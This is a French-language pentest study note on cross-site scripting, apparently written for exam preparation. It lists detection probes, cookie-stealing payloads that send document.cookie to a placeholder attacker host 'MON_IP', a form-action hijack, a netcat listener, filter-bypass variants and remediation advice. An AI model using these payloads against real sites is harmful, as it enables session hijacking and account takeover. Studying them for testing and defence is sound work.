---
technique: "Cross-Site Scripting (XSS)"
os: Web
categorie: Injection
tags: [web, xss, javascript, injection]
---

> [[HOME]] · [[00-Methodologie-Web-Pentest]]

# Cross-Site Scripting (XSS)

Principe : injecter du **JavaScript** qui s'exécute dans le navigateur d'une victime, parce qu'une donnée utilisateur est renvoyée dans la page **sans échappement**. Sert à **voler des sessions**, faire des actions au nom de la victime, ou défacer.

---

## 1. Les 3 types
- **Reflected** : le payload est dans la requête et renvoyé immédiatement (lien piégé). Le plus courant en examen.
- **Stored** : le payload est enregistré (commentaire, profil) et s'exécute pour **chaque visiteur** — le plus dangereux.
- **DOM-based** : l'injection se passe côté client via du JS qui manipule le DOM (`location.hash`, `innerHTML`).

---

## 2. Détection
```html
<script>alert(1)</script>
"><script>alert(1)</script>
<img src=x onerror=alert(1)>
<svg onload=alert(1)>
'"><svg/onload=alert(document.domain)>
```
Teste dans chaque champ réfléchi. Regarde **où** et **comment** ta donnée réapparaît (dans du HTML ? un attribut ? du JS ?) → adapte le payload et les caractères d'échappement (`">`, `';`).

---

## 3. Exploitation

**Vol de cookie de session** :
```html
<script>document.location='http://MON_IP/c?='+document.cookie</script>
<script>new Image().src='http://MON_IP/?c='+document.cookie</script>
```
Côté attaquant : `nc -lvnp 80` ou `python3 -m http.server` pour récupérer le cookie, puis on le rejoue dans le navigateur (session hijacking).

**Keylogger / action forcée** (stored) :
```html
<script>document.forms[0].action='http://MON_IP/steal';</script>
```

---

## 4. Contournements de filtres
```html
<ScRiPt>alert(1)</ScRiPt>            (casse)
<img src=x onerror="alert`1`">        (backticks, pas de parenthèses)
<svg/onload=alert(1)>                 (pas d'espace)
javascript:alert(1)                   (dans un href)
&lt;script&gt; décodé par l'appli     (double encodage)
```

---

## Note pour un examen pentest
Le XSS est surtout utile quand il y a une **victime** (admin qui consulte). En environnement machine (PT1), il sert moins au foothold direct que SQLi/upload/LFI, mais peut permettre de **voler une session admin** (puis accès au panel → upload → RCE). Priorise-le après les vecteurs RCE.

## Remédiation
- **Échapper** toute sortie selon le contexte (HTML, attribut, JS, URL).
- **Content-Security-Policy**, cookies `HttpOnly` (le JS ne peut plus lire le cookie), validation des entrées.
